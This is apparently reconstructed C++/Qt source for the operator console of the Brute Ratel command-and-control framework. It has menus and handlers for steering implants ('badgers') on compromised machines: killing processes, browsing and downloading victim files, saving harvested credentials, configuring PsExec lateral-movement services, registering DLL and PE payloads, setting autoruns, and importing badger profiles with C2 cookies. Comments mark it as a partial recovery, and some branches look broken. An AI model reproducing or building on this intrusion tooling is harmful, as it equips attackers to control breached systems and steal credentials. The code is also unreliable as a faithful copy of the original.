    QAction *aFile = arsenal->addAction(QIcon(QString::fromUtf8(":/icons/folder.png")),
                                        QString::fromUtf8("File Explorer"));
    connect(aFile, &QAction::triggered, this, [this, rows]() { badger_file_explorer(rows); });
    QAction *aClick = menu->addAction(QIcon(QString::fromUtf8(":/icons/clickscript.png")),
                                      QString::fromUtf8("Load Clickscript"));
    connect(aClick, &QAction::triggered, this, [this, rows]() { badger_clickscript(rows); });
    menu->addSeparator();
    QAction *aRem = menu->addAction(QIcon(QString::fromUtf8(":/icons/remove.png")),
                                    QString::fromUtf8("Remove"));
    connect(aRem, &QAction::triggered, this, [this, rows]() { badger_remove(rows); });
    QAction *aExp = menu->addAction(QIcon(QString::fromUtf8(":/icons/csv.png")),
                                    QString::fromUtf8("Export To CSV"));
    connect(aExp, &QAction::triggered, this, [this, rows]() { badger_export(rows); });
    QAction *aDead = menu->addAction(QIcon(QString::fromUtf8(":/icons/dead.png")),
                                     QString::fromUtf8("Mark Dead"));
    connect(aDead, &QAction::triggered, this, [this, rows]() { badger_markdead(rows); });
    QMenu *colorMenu = menu->addMenu(QIcon(QString::fromUtf8(":/icons/color.png")),
                                     QString::fromUtf8("Color"));
    QAction *aTextColor = colorMenu->addAction(QIcon(QString::fromUtf8(":/icons/text.png")),
                                               QString::fromUtf8("Change Text Color"));
    connect(aTextColor, &QAction::triggered, this, [this, rows]() { badger_textcolor(rows); });
    QAction *aBgColor = colorMenu->addAction(QIcon(QString::fromUtf8(":/icons/backgd.png")),
                                             QString::fromUtf8("Change Background Color"));
    connect(aBgColor, &QAction::triggered, this, [this, rows]() { badger_backgroundcolor(rows); });
    QAction *aReset = colorMenu->addAction(QIcon(QString::fromUtf8(":/icons/refresh.png")),
                                           QString::fromUtf8("Reset Color"));
    connect(aReset, &QAction::triggered, this, [this, rows]() { badger_resetcolor(rows); });
    menu->addSeparator();
    QAction *aExitT = menu->addAction(QIcon(QString::fromUtf8(":/icons/logout.png")),
                                      QString::fromUtf8("Exit Thread"));
    connect(aExitT, &QAction::triggered, this, [this, rows]() { badger_exitthread(rows); });
    QAction *aExitP = menu->addAction(QIcon(QString::fromUtf8(":/icons/exitprocess.png")),
                                      QString::fromUtf8("Exit Process"));
    connect(aExitP, &QAction::triggered, this, [this, rows]() { badger_exitprocess(rows); });
    menu->popup(ui->tableWidget_badger->viewport()->mapToGlobal(pos));
    ui->tableWidget_badger->blockSignals(false);
}

void ControlCentrev2::downloadsMenu(QPoint const &pos) {
    ui->tableWidget_downloads->blockSignals(true);
    const QList<int> rows = ccSelectedRows(ui->tableWidget_downloads);
    ui->tableWidget_downloads->blockSignals(false);
    if (rows.isEmpty())
        return;
    QMenu *menu = new QMenu(this);
    menu->setAttribute(Qt::WA_DeleteOnClose);
    QAction *aView = menu->addAction(QIcon(QString::fromUtf8(":/icons/eye.png")),
                                     QString::fromUtf8("View"));
    connect(aView, &QAction::triggered, this, [this, rows]() {
        static const QStringList allowed = {
            QString::fromUtf8("jpg"), QString::fromUtf8("png"), QString::fromUtf8("jpeg"),
            QString::fromUtf8("bmp"), QString::fromUtf8("txt"), QString::fromUtf8("log"),
            QString::fromUtf8("ps1"), QString::fromUtf8("bat"), QString::fromUtf8("sh"),
            QString::fromUtf8("key"), QString::fromUtf8("pem"), QString::fromUtf8("crt"),
            QString::fromUtf8("conf")
        };
        for (int row : rows) {
            const QString filename = ccCell(ui->tableWidget_downloads, row, 0);
            const QString full = QString::fromUtf8("downloads/") + filename;
            const QString ext = full.section(QString::fromUtf8("."), -1).toLower();
            if (allowed.contains(ext)) {
                QJsonObject o;
                o.insert(QString::fromUtf8("task"), 23);
                o.insert(QString::fromUtf8("log_view"), full);
                o.insert(QString::fromUtf8("path"), QString());
                sendWMessage(o);
            } else {
                ccShowMessage(this, QString::fromUtf8("Error"),
                              QString::fromUtf8("Only image/text or script based files can be viewed"));
            }
        }
    });
    QAction *aDownload = menu->addAction(QIcon(QString::fromUtf8(":/icons/download.png")),
                                         QString::fromUtf8("Download"));
    connect(aDownload, &QAction::triggered, this, [this, rows]() {
        const QString dir = QFileDialog::getExistingDirectory(
            this, QString::fromUtf8("Save to folder"), ccLastDir(this),
            QFileDialog::DontUseNativeDialog);
        if (dir.isEmpty())
            return;
        ccSetLastDir(this, QFileInfo(dir).path());
        for (int row : rows) {
            const QString filename = ccCell(ui->tableWidget_downloads, row, 0);
            const QString savePath = dir + QString::fromUtf8("/") + filename;
            const QString source = QString::fromUtf8("downloads/") + filename;
            DownloadProgress *dlg = new DownloadProgress(this);
            dlg->setAttribute(Qt::WA_DeleteOnClose);
            dlg->setProperty("_dwld_file", source);
            dlg->setProperty("_save_path", savePath);
            dlg->setProperty("_url", property("_address"));
            dlg->setProperty("_user", property("_user"));
            dlg->setProperty("_token", property("_token"));
            // recovered partial: original passed (dwldFile, savePath, url,
            // user, token) through the ctor; generated header uses dynamic props.
            dlg->show();
            dlg->ws_downloadConn();
        }
        ccShowMessage(this, QString::fromUtf8("Info"),
                      QString::fromUtf8("Download(s) complete"));
    });
    QAction *aDelete = menu->addAction(QIcon(QString::fromUtf8(":/icons/remove.png")),
                                       QString::fromUtf8("Delete"));
    connect(aDelete, &QAction::triggered, this, [this, rows]() {
        QTableWidget *table = ui->tableWidget_downloads;
        table->blockSignals(true);
        for (int i = rows.size() - 1; i >= 0; --i) {
            const QString filename = ccCell(table, rows.at(i), 0);
            QJsonObject o;
            o.insert(QString::fromUtf8("task"), 23);
            o.insert(QString::fromUtf8("delete"), QString::fromUtf8("downloads/") + filename);
            sendWMessage(o);
            if (rows.at(i) < table->rowCount())
                table->removeRow(rows.at(i));
        }
        table->blockSignals(false);
    });
    menu->popup(ui->tableWidget_downloads->viewport()->mapToGlobal(pos));
}

// ---------------------------------------------------------------------------
// Credentials / profiles / user dialogs
// ---------------------------------------------------------------------------

void ControlCentrev2::add_creds_clicked() {
    AddCreds *dlg = new AddCreds(ccWs(this), this);
    dlg->setAttribute(Qt::WA_DeleteOnClose);
    dlg->setLastSavedDirectory(ccLastDir(this));
    dlg->show();
}

void ControlCentrev2::save_creds_clicked() {
    ui->tableWidget_creds->blockSignals(true);
    QJsonObject out;
    const int rows = ui->tableWidget_creds->rowCount();
    for (int row = 0; row < rows; ++row) {
        QJsonObject cred;
        cred.insert(QString::fromUtf8("user"), ccCell(ui->tableWidget_creds, row, 0));
        // Original field name is literally "passowrd" (typo preserved).
        cred.insert(QString::fromUtf8("passowrd"), ccCell(ui->tableWidget_creds, row, 1));
        cred.insert(QString::fromUtf8("domain"), ccCell(ui->tableWidget_creds, row, 2));
        cred.insert(QString::fromUtf8("note"), ccCell(ui->tableWidget_creds, row, 3));
        out.insert(QString::number(row), cred);
    }
    ui->tableWidget_creds->blockSignals(false);
    const QString json = QString::fromUtf8(
        QJsonDocument(out).toJson(QJsonDocument::Compact));
    const QString path = QFileDialog::getSaveFileName(
        this, QString::fromUtf8("Save to file"), QString(), ccLastDir(this),
        nullptr, QFileDialog::DontUseNativeDialog);
    if (path.isEmpty())
        return;
    ccUpdateLastDirFromPath(this, path);
    QFile file(path);
    if (!file.open(QIODevice::WriteOnly | QIODevice::Truncate)) {
        ccShowMessage(this, QString::fromUtf8("Error"), QString::fromUtf8("Unable to open file"));
        return;
    }
    QTextStream stream(&file);
    stream << json;
    file.flush();
    file.close();
    ccShowCopyMessage(this, QString::fromUtf8("Saved"),
                      QString::fromUtf8("File saved to "), path);
}

void ControlCentrev2::adduser_clicked() {
    QJsonObject result;
    AddNewUser dlg(&result, this);
    dlg.setAttribute(Qt::WA_DeleteOnClose);
    if (dlg.exec() == QDialog::Accepted && !result.isEmpty()) {
        QJsonObject o;
        o.insert(QString::fromUtf8("task"), 2);
        o.insert(QString::fromUtf8("create"), result);
        sendWMessage(o);
    }
}

void ControlCentrev2::deluser_clicked() {
    QStringList users;
    auto collect = [](QTableWidget *table, QStringList *out) {
        for (int r = 0; r < table->rowCount(); ++r) {
            const QString u = ccCell(table, r, 0);
            if (!u.isEmpty())
                out->append(u);
        }
    };
    collect(ui->tableWidget_act_users, &users);
    collect(ui->tableWidget_inact_users, &users);
    QString result;
    DelUser dlg(&result, &users, this);
    dlg.setAttribute(Qt::WA_DeleteOnClose);
    if (dlg.exec() == QDialog::Accepted && !result.isEmpty()) {
        QJsonObject o;
        o.insert(QString::fromUtf8("task"), 3);
        o.insert(QString::fromUtf8("delete"), result);
        sendWMessage(o);
    } else if (dlg.result() != QDialog::Accepted) {
        // original shows no-removable message when no users / not accepted;
        // keep the no-removable hint for empty user list.
        if (users.isEmpty())
            ccShowMessage(this, QString::fromUtf8("Error"),
                          QString::fromUtf8("No removable operators"));
    }
}

void ControlCentrev2::kickuser_clicked() {
    QStringList users;
    auto collect = [](QTableWidget *table, QStringList *out) {
        for (int r = 0; r < table->rowCount(); ++r) {
            const QString u = ccCell(table, r, 0);
            if (!u.isEmpty())
                out->append(u);
        }
    };
    collect(ui->tableWidget_act_users, &users);
    collect(ui->tableWidget_inact_users, &users);
    QJsonObject result;
    KickUser dlg(&result, &users, this);
    dlg.setAttribute(Qt::WA_DeleteOnClose);
    if (dlg.exec() == QDialog::Accepted && !result.isEmpty()) {
        QJsonObject o;
        o.insert(QString::fromUtf8("task"), 4);
        o.insert(QString::fromUtf8("k_user"), result);
        sendWMessage(o);
    } else if (users.isEmpty()) {
        ccShowMessage(this, QString::fromUtf8("Error"),
                      QString::fromUtf8("No removable users"));
    }
}

void ControlCentrev2::change_psexec_config_clicked() {
    PayloadServiceInfo *dlg = new PayloadServiceInfo(this);
    dlg->setAttribute(Qt::WA_DeleteOnClose);
    if (dlg->exec() == QDialog::Accepted) {
        const QString svcName = dlg->property("_service_name").toString();
        const QString svcDesc = dlg->property("_service_description").toString();
        QJsonObject o;
        o.insert(QString::fromUtf8("task"), 13);
        o.insert(QString::fromUtf8("type"), QString::fromUtf8("update"));
        o.insert(QString::fromUtf8("svc_name"), svcName);
        o.insert(QString::fromUtf8("svc_desc"), svcDesc);
        sendWMessage(o);
    }
}

void ControlCentrev2::on_tableWidget_badger_itemDoubleClicked(QTableWidgetItem *item) {
    if (!item)
        return;
    ui->tableWidget_badger->blockSignals(true);
    const int row = ui->tableWidget_badger->row(item);
    QList<int> rows;
    if (row >= 0)
        rows.append(row);
    badger_load(rows, 0);
    ui->tableWidget_badger->blockSignals(false);
}

void ControlCentrev2::upload_cmd_profile_clicked() {
    const QString path = QFileDialog::getOpenFileName(
        this, QString::fromUtf8("Select commands json profile"), QString(), ccLastDir(this),
        nullptr, QFileDialog::DontUseNativeDialog);
    if (path.isEmpty())
        return;
    ccUpdateLastDirFromPath(this, path);
    QFile file(path);
    if (!file.open(QIODevice::ReadOnly))
        return;
    QTextStream in(&file);
    const QJsonObject root = QJsonDocument::fromJson(in.readAll().toUtf8()).object();
    file.close();
    QJsonObject o;
    o.insert(QString::fromUtf8("task"), 62);
    const QStringList keys = {
        QString::fromUtf8("register_dll"), QString::fromUtf8("register_exe"),
        QString::fromUtf8("register_pe"), QString::fromUtf8("register_pe_inline"),
        QString::fromUtf8("register_obj"), QString::fromUtf8("register_psexec")
    };
    bool any = false;
    for (const QString &k : keys) {
        if (root.contains(k)) {
            o.insert(k, root.value(k));
            any = true;
        }
    }
    if (any)
        sendWMessage(o);
}

void ControlCentrev2::upload_autorun_profile_clicked() {
    const QString path = QFileDialog::getOpenFileName(
        this, QString::fromUtf8("Select autoruns json profile"), QString(), ccLastDir(this),
        nullptr, QFileDialog::DontUseNativeDialog);
    if (path.isEmpty())
        return;
    ccUpdateLastDirFromPath(this, path);
    QFile file(path);
    if (!file.open(QIODevice::ReadOnly))
        return;
    QTextStream in(&file);
    const QJsonObject root = QJsonDocument::fromJson(in.readAll().toUtf8()).object();
    file.close();
    if (root.contains(QString::fromUtf8("autoruns"))) {
        QJsonObject o;
        o.insert(QString::fromUtf8("task"), 33);
        o.insert(QString::fromUtf8("autoruns"), root.value(QString::fromUtf8("autoruns")));
        sendWMessage(o);
    }
}

void ControlCentrev2::upload_clickscript_profile_clicked() {
    const QString path = QFileDialog::getOpenFileName(
        this, QString::fromUtf8("Select clickscript json profile"), QString(), ccLastDir(this),
        nullptr, QFileDialog::DontUseNativeDialog);
    if (path.isEmpty())
        return;
    ccUpdateLastDirFromPath(this, path);
    QFile file(path);
    if (!file.open(QIODevice::ReadOnly))
        return;
    QTextStream in(&file);
    const QJsonObject root = QJsonDocument::fromJson(in.readAll().toUtf8()).object();
    file.close();
    if (root.contains(QString::fromUtf8("click_script"))) {
        QJsonObject o;
        o.insert(QString::fromUtf8("task"), 43);
        o.insert(QString::fromUtf8("type"), QString::fromUtf8("set"));
        o.insert(QString::fromUtf8("click_script"), root.value(QString::fromUtf8("click_script")));
        sendWMessage(o);
    }
}

void ControlCentrev2::add_badger_token_clicked() {
    const QString path = QFileDialog::getOpenFileName(
        this, QString::fromUtf8("Select badger's profile"), QString(), ccLastDir(this),
        nullptr, QFileDialog::DontUseNativeDialog);
    if (path.isEmpty())
        return;
    ccUpdateLastDirFromPath(this, path);
    QFile file(path);
    if (!file.open(QIODevice::ReadOnly))
        return;
    QTextStream in(&file);
    const QJsonObject root = QJsonDocument::fromJson(in.readAll().toUtf8()).object();
    file.close();
    const QStringList required = {
        QString::fromUtf8("b_arch"), QString::fromUtf8("b_bld"), QString::fromUtf8("b_c2"),
        QString::fromUtf8("b_c2_id"), QString::fromUtf8("b_cookie"),
        QString::fromUtf8("b_h_name"), QString::fromUtf8("b_ip"), QString::fromUtf8("b_l_ip"),
        QString::fromUtf8("b_p_name"), QString::fromUtf8("b_pid"), QString::fromUtf8("b_seen"),
        QString::fromUtf8("b_tid"), QString::fromUtf8("b_uid"), QString::fromUtf8("b_wver"),
        QString::fromUtf8("dead"), QString::fromUtf8("is_pvt"),
        QString::fromUtf8("pipeline"), QString::fromUtf8("pvt_master")
    };
    QJsonObject filtered;
    const QStringList keys = root.keys();
    for (const QString &key : keys) {
        const QJsonObject badger = root.value(key).toObject();
        bool ok = true;
        for (const QString &field : required) {
            if (!badger.contains(field)) {
                ccShowMessage(this, QString::fromUtf8("Error"),
                              QString::fromUtf8("Missing field: '") + field + QString::fromUtf8("'"));
                ok = false;
                break;
            }
        }
        if (!ok)
            return;
        filtered.insert(key, badger);
    }
    if (!filtered.isEmpty()) {
        QJsonObject o;
        o.insert(QString::fromUtf8("task"), 59);
        o.insert(QString::fromUtf8("bgr_list"), filtered);
        o.insert(QString::fromUtf8("add"), true);
        sendWMessage(o);
    }
}


// ---------------------------------------------------------------------------
// Server configuration / task dispatcher
// ---------------------------------------------------------------------------

void ControlCentrev2::serverConfigurationParser(QJsonObject obj) {
    const bool access = obj.value(QString::fromUtf8("access")).toBool(false);
    const bool status = obj.value(QString::fromUtf8("status")).toBool(false);
    const int task = obj.value(QString::fromUtf8("task")).toInt(0);
    if (!access)
        return;

    auto info = [this](const QString &text) {
        ccShowMessage(this, QString::fromUtf8("Info"), text);
    };
    auto error = [this](const QString &text) {
        ccShowMessage(this, QString::fromUtf8("Error"), text);
    };
    auto appendEvent = [this](const QString &text, const QString &color) {
        QString html = QString::fromUtf8("<p>");
        if (!color.isEmpty())
            html += QString::fromUtf8("<span style=\"color:") + color + QString::fromUtf8("\">");
        html += text.toHtmlEscaped();
        if (!color.isEmpty())
            html += QString::fromUtf8("</span>");
        html += QString::fromUtf8("</p>");
        ui->textEdit_eventlogs->append(html);
    };

    switch (task) {
    case 0: {
        if (obj.contains(QString::fromUtf8("version")) &&
            obj.contains(QString::fromUtf8("init"))) {
            const QString serverVersion = obj.value(QString::fromUtf8("version")).toString();
            const QString cmdVersion = property("_version").toString();
            if (serverVersion != cmdVersion) {
                const QString msg =
                    QString::fromUtf8("Ratel Server and Commander version mismatch. Ratel Server is version '")
                    + serverVersion + QString::fromUtf8("', but Commander is version '")
                    + cmdVersion
                    + QString::fromUtf8("'. This may cause unexpected issues. To fix this error, make sure both versions are the same");
                error(msg);
            }
            appendEvent(QString::fromUtf8("[#] Brute Ratel server version: [") + serverVersion
                            + QString::fromUtf8("]"),
                        QString::fromUtf8("#bf3434"));
            appendEvent(QString::fromUtf8("[#] Server active since: ")
                            + obj.value(QString::fromUtf8("init")).toString()
                            + QString::fromUtf8(" UTC"),
                        QString::fromUtf8("#bf3434"));
            appendEvent(QString::fromUtf8("[#] Loading last 100 lines..."),
                        QString::fromUtf8("#bf3434"));
        }
        if (obj.contains(QString::fromUtf8("license"))) {
            QString text = obj.value(QString::fromUtf8("license")).toString();
            if (obj.contains(QString::fromUtf8("expiry")))
                text += QString::fromUtf8(" | Expiry: ")
                        + obj.value(QString::fromUtf8("expiry")).toString();
            ui->label_licensingInfo->setText(text);
        }
        break;
    }
    case 2:
        if (status) {
            if (obj.contains(QString::fromUtf8("user")))
                info(QString::fromUtf8("Operator added: '")
                     + obj.value(QString::fromUtf8("user")).toString() + QString::fromUtf8("'"));
        } else {
            error(QString::fromUtf8("Error adding Operator"));
        }
        break;
    case 3:
        if (status) {
            if (obj.contains(QString::fromUtf8("user")))
                info(QString::fromUtf8("Operator removed: '")
                     + obj.value(QString::fromUtf8("user")).toString() + QString::fromUtf8("'"));
        } else {
            error(QString::fromUtf8("Error removing Operator"));
        }
        break;
    case 4:
        if (status)
            info(QString::fromUtf8("Operator password has been reset"));
        else
            error(QString::fromUtf8("Error resetting Operator password"));
        break;
    case 6:
        if (!status) {
            if (obj.contains(QString::fromUtf8("listener")) &&
                obj.contains(QString::fromUtf8("profile"))) {
                AddListener *dlg = new AddListener(this);
                dlg->setAttribute(Qt::WA_DeleteOnClose);
                dlg->setProperty("_ws", property("_ws"));
                dlg->setProperty("_bind_ips", property("_bind_ips"));
                dlg->setProperty("_existing_names", obj.value(QString::fromUtf8("profile")));
                dlg->setLastSavedDirectory(ccLastDir(this));
                dlg->show();
                const QString lname = obj.value(QString::fromUtf8("listener")).toString();
                const QJsonObject profile =
                    obj.value(QString::fromUtf8("profile")).toObject();
                dlg->updateListenerInfo(profile, lname);
                break;
            }
            error(QString::fromUtf8("Error creating listener"));
            break;
        }
        if (obj.contains(QString::fromUtf8("listener")))
            info(QString::fromUtf8("Listener started: '")
                 + obj.value(QString::fromUtf8("listener")).toString() + QString::fromUtf8("'"));
        break;
    case 7:
        if (!status)
            error(QString::fromUtf8("Error stopping listener"));
        break;
    case 9:
        if (status)
            info(QString::fromUtf8("Listener URI added"));
        else
            error(QString::fromUtf8("Error adding listener URI"));
        break;
    case 10:
    case 11:
        if (status) {
            if (obj.contains(QString::fromUtf8("hosted"))) {
                const QJsonObject hosted = obj.value(QString::fromUtf8("hosted")).toObject();
                if (hosted.isEmpty())
                    info(QString::fromUtf8("No hosted files"));
                else
                    showHosted(hosted);
            } else {
                error(QString::fromUtf8("Error listing hosted files"));
            }
        } else {
            error(QString::fromUtf8("Error listing hosted files"));
        }
        break;
    case 12:
    case 27:
    case 38: {
        if (!status) {
            error(QString::fromUtf8("Error loading graph"));
            break;
        }
        if (!obj.contains(QString::fromUtf8("graphs")) ||
            !obj.contains(QString::fromUtf8("path"))) {
            error(QString::fromUtf8("Cannot load graphs"));
            break;
        }
        const QJsonObject graphs = obj.value(QString::fromUtf8("graphs")).toObject();
        QString resource = (task == 12) ? QString::fromUtf8(":/embedded/badger_graph.html")
                                        : QString::fromUtf8(":/embedded/mitre_graph.html");
        QString metaHtml;
        if (task == 12 && obj.contains(QString::fromUtf8("graph_meta"))) {
            const QJsonObject meta = obj.value(QString::fromUtf8("graph_meta")).toObject();
            if (!meta.isEmpty()) {
                QFile metaFile(QString::fromUtf8(":/embedded/badger_meta.html"));
                if (metaFile.open(QIODevice::ReadOnly)) {
                    const QString tmpl = QString::fromUtf8(metaFile.readAll());
                    metaFile.close();
                    const QStringList bkeys = meta.keys();
                    for (const QString &bid : bkeys) {
                        const QJsonObject b = meta.value(bid).toObject();
                        QString item = tmpl;
                        item.replace(QString::fromUtf8("BADGER_ID"), bid);
                        item.replace(QString::fromUtf8("BADGER_HOST"),
                                     b.value(QString::fromUtf8("b_h_name")).toString());
                        item.replace(QString::fromUtf8("BADGER_IP"),
                                     b.value(QString::fromUtf8("b_l_ip")).toString());
                        item.replace(QString::fromUtf8("BADGER_USER"),
                                     b.value(QString::fromUtf8("b_uid")).toString());
                        item.replace(QString::fromUtf8("BADGER_PID"),
                                     b.value(QString::fromUtf8("b_pid")).toString());
                        item.replace(QString::fromUtf8("BADGER_PROCESS"),
                                     b.value(QString::fromUtf8("b_p_name")).toString());
                        metaHtml += item + QString::fromUtf8("\n");
                    }
                }
            }
        }
        const QString graphJson = QString::fromUtf8(
            QJsonDocument(graphs).toJson(QJsonDocument::Indented));
        QFile tplFile(resource);
        if (!tplFile.open(QIODevice::ReadOnly)) {
            error(QString::fromUtf8("Cannot load graphs"));
            break;
        }
        QString html = QString::fromUtf8(tplFile.readAll());
        tplFile.close();
        html.replace(QString::fromUtf8("EMBED_WIDTH_OF_GRAPH"), QString::fromUtf8("1920"));
        html.replace(QString::fromUtf8("EMBED_HEIGHT_OF_GRAPH"),
                     task == 27 ? QString::fromUtf8("3500") : QString::fromUtf8("1500"));
        html.replace(QString::fromUtf8("EMBED_JSON_GRAPH_STRUCT"), graphJson);
        if (task == 12 && !metaHtml.isEmpty())
            html.replace(QString::fromUtf8("EMBEDED_BADGER_META"), metaHtml);
        QString path = obj.value(QString::fromUtf8("path")).toString();
        if (!path.endsWith(QString::fromUtf8(".html")))
            path += QString::fromUtf8(".html");
        QFile out(path);
        if (!out.open(QIODevice::WriteOnly)) {
            error(QString::fromUtf8("Unable to write file"));
            break;
        }
        out.write(html.toUtf8());
        out.flush();
        out.close();
        ccShowCopyMessage(this, QString::fromUtf8("Info"),
                          QString::fromUtf8("Graph saved to:"), path);
        break;
    }
    case 13:
        if (status) {
            if (obj.contains(QString::fromUtf8("type"))) {
                const QString type = obj.value(QString::fromUtf8("type")).toString();
                if (type == QString::fromUtf8("update")) {
                    info(QString::fromUtf8("PsExec configuration changed"));
                } else if (type == QString::fromUtf8("psexec_config")) {
                    QJsonObject cfg = obj;
                    cfg.remove(QString::fromUtf8("access"));
                    cfg.remove(QString::fromUtf8("task"));
                    cfg.remove(QString::fromUtf8("type"));
                    cfg.remove(QString::fromUtf8("status"));
                    const QJsonObject pc = cfg.value(QString::fromUtf8("psexec_config")).toObject();
                    ui->textEdit_scratchpad->setPlainText(QString::fromUtf8(
                        QJsonDocument(pc).toJson(QJsonDocument::Compact)));
                    ui->dockWidget->show();
                    ui->dockWidget->raise();
                }
            }
        }
        break;
    case 19:
        if (status) {
            if (obj.contains(QString::fromUtf8("badger_q")))
                badgerQParser(obj.value(QString::fromUtf8("badger_q")).toObject());
            else
                error(QString::fromUtf8("Error listing badger queue"));
        } else {
            error(QString::fromUtf8("Error listing badger queue"));
        }
        break;
    case 21:
        if (status) {
            if (obj.contains(QString::fromUtf8("auth"))) {
                ui->dockWidget->show();
                ui->dockWidget->raise();
                const QJsonObject auth = obj.value(QString::fromUtf8("auth")).toObject();
                ui->textEdit_scratchpad->setText(QString::fromUtf8(
                    QJsonDocument(auth).toJson(QJsonDocument::Compact)));
            } else {
                info(QString::fromUtf8("Listener authentication changed"));
            }
        } else {
            error(QString::fromUtf8("Error listing/adding listener authentication key"));
        }
        break;
    case 22:
        if (status) {
            obj.remove(QString::fromUtf8("status"));
            obj.remove(QString::fromUtf8("task"));
            obj.remove(QString::fromUtf8("access"));
            obj.remove(QString::fromUtf8("cmdMap"));
            obj.remove(QString::fromUtf8("watchlist"));
            const QStringList keys = obj.keys();
            for (const QString &k : keys) {
                if (obj.value(k).isNull() || obj.value(k).isUndefined())
                    obj.remove(k);
            }
            ui->dockWidget->show();
            ui->dockWidget->raise();
            ui->textEdit_scratchpad->setPlainText(QString::fromUtf8(
                QJsonDocument(obj).toJson(QJsonDocument::Compact)));
            setProperty("_scratchpad_editable", true);
            ui->textEdit_scratchpad->setReadOnly(true);
        } else {
            error(QString::fromUtf8("Error listing server profile"));
        }
        break;
    case 23:
        if (status) {
            if (obj.contains(QString::fromUtf8("type"))) {
                logWriter(obj);
            } else if (obj.contains(QString::fromUtf8("info"))) {
                logParser(obj.value(QString::fromUtf8("info")).toObject());
            } else if (obj.contains(QString::fromUtf8("downloads"))) {
                const bool notify = obj.value(QString::fromUtf8("notify")).toBool(false);
                configureDownloadObject(obj.value(QString::fromUtf8("downloads")).toObject(), notify);
            } else if (obj.contains(QString::fromUtf8("err"))) {
                error(QString::fromUtf8("Download file too large (50 MB Max)"));
            } else if (obj.contains(QString::fromUtf8("info"))) {
                error(QString::fromUtf8("Error loading logs"));
            }
        } else {
            error(QString::fromUtf8("Error loading logs"));
        }
        break;
    case 24: {
        if (obj.contains(QString::fromUtf8("server_bind"))) {
            QStringList bindIps;
            const QJsonArray arr = obj.value(QString::fromUtf8("server_bind")).toArray();
            for (int i = 0; i < arr.size(); ++i)
                bindIps.append(arr.at(i).toString());
            setProperty("_bind_ips", bindIps);
        }
        if (obj.contains(QString::fromUtf8("listeners")))
            listenerParser(obj.value(QString::fromUtf8("listeners")).toObject());
        if (obj.contains(QString::fromUtf8("badgers")))
            badgerParser(obj.value(QString::fromUtf8("badgers")).toObject());
        if (obj.contains(QString::fromUtf8("users")))
            userParser(obj.value(QString::fromUtf8("users")).toObject());
        if (obj.contains(QString::fromUtf8("credentials")))
            credParser(obj.value(QString::fromUtf8("credentials")).toArray());
        if (obj.contains(QString::fromUtf8("cmdMap"))) {
            const QJsonObject cmdMap = obj.value(QString::fromUtf8("cmdMap")).toObject();
            QMap<QString, BadgerHelpManager> *all = ccHelpMap(this, "_help_map");
            QMap<QString, BadgerHelpManager> *minMap = ccHelpMap(this, "_help_map_min");
            QMap<QString, BadgerHelpManager> *netMap = ccHelpMap(this, "_help_map_net");
            const QStringList keys = cmdMap.keys();
            for (const QString &key : keys) {
                const QJsonObject c = cmdMap.value(key).toObject();
                BadgerHelpManager h;
                h.help0 = c.value(QString::fromUtf8("description")).toString();
                h.help1 = c.value(QString::fromUtf8("supported_cmd")).toString();
                h.help2 = c.value(QString::fromUtf8("artifact")).toString();
                h.help3 = c.value(QString::fromUtf8("mainArgs")).toString();
                h.help4 = c.value(QString::fromUtf8("optionalArg")).toString();
                h.help5 = c.value(QString::fromUtf8("example")).toString();
                h.minArgs = c.value(QString::fromUtf8("minimumArgCount")).toInt(0);
                h.help6 = c.value(QString::fromUtf8("badgerType")).toString();
                all->insert(key, h);
                const QString bt = h.help6;
                if (bt.contains(QString::fromUtf8("min")))
                    minMap->insert(key, h);
                if (bt.contains(QString::fromUtf8("net")))
                    netMap->insert(key, h);
            }
        }
        if (obj.contains(QString::fromUtf8("dashboard")))
            updateDashboard(obj.value(QString::fromUtf8("dashboard")).toObject());
        if (obj.contains(QString::fromUtf8("downloads")))
            configureDownloadObject(obj.value(QString::fromUtf8("downloads")).toObject(), false);
        if (obj.contains(QString::fromUtf8("watchlist"))) {
            const QString watch = obj.value(QString::fromUtf8("watchlist")).toString();
            QStringList lines = watch.split(QString::fromUtf8("\n"));
            lines.removeAll(QString());
            static const QStringList greenList = {
                QString::fromUtf8("Stage zero authenticated"), QString::fromUtf8("Staged"),
                QString::fromUtf8("Profile stage enabled"),
                QString::fromUtf8("DNS task download complete"),
                QString::fromUtf8("Started socks proxy"),
                QString::fromUtf8("Proxychain client connected"),
                QString::fromUtf8("Credentials updated"), QString::fromUtf8("Riot Control =>"),
                QString::fromUtf8("Profile changed for badger"),
                QString::fromUtf8("Webhook enabled for"),
                QString::fromUtf8("Listener started by"),
                QString::fromUtf8("File download complete"),
                QString::fromUtf8("Starting listener"),
                QString::fromUtf8("Starting handler"),
                QString::fromUtf8("Payload configuration added")
            };
            static const QStringList redList = {
                QString::fromUtf8("Error"), QString::fromUtf8("Invalid"),
                QString::fromUtf8("Stage count is zero"), QString::fromUtf8("No stage configured"),
                QString::fromUtf8("Stopped socks proxy"),
                QString::fromUtf8("Suspicious DNS-A query"),
                QString::fromUtf8("Suspicious DNS-TXT query"),
                QString::fromUtf8("Webhook disabled for"),
                QString::fromUtf8("DNS listener shutdown"), QString::fromUtf8("DNS listener killed"),
                QString::fromUtf8("Listener killed"), QString::fromUtf8("Listener shutdown"),
                QString::fromUtf8("Cannot host files on a DNS server")
            };
            static const QStringList yellowList = {
                QString::fromUtf8("DNS debug logs"), QString::fromUtf8("DNS-A query received"),
                QString::fromUtf8("DNS-A Idling"), QString::fromUtf8("DNS-TXT query received"),
                QString::fromUtf8("Restoring saved profile"),
                QString::fromUtf8("Listener authentication changed"),
                QString::fromUtf8("Removed authentication key"),
                QString::fromUtf8("badger generated")
            };
            for (const QString &line : lines) {
                QString color = QString::fromUtf8("#2ce5f2");
                if (line.contains(QString::fromUtf8("[Initial Access]")))
                    color = QString::fromUtf8("#44e019");
                else {
                    bool hit = false;
                    for (const QString &s : redList)
                        if (line.contains(s)) { hit = true; break; }
                    if (hit) {
                        color = QString::fromUtf8("#e03131");
                    } else {
                        hit = false;
                        for (const QString &s : yellowList)
                            if (line.contains(s)) { hit = true; break; }
                        if (hit)
                            color = QString::fromUtf8("#ebae21");
                        else {
                            hit = false;
                            for (const QString &s : greenList)
                                if (line.contains(s)) { hit = true; break; }
                            if (!hit)
                                color = QString();
                        }
                    }
                }
                appendEvent(line, color);
            }
            ui->textEdit_eventlogs->moveCursor(QTextCursor::End);
        }
        break;
    }
    case 28: {
        if (!status) {
            error(QString::fromUtf8("Error editing listeners"));
            break;
        }
        if (obj.contains(QString::fromUtf8("listener")) &&
            obj.contains(QString::fromUtf8("profile_list"))) {
            const QJsonObject listener = obj.value(QString::fromUtf8("listener")).toObject();
            const QStringList lkeys = listener.keys();
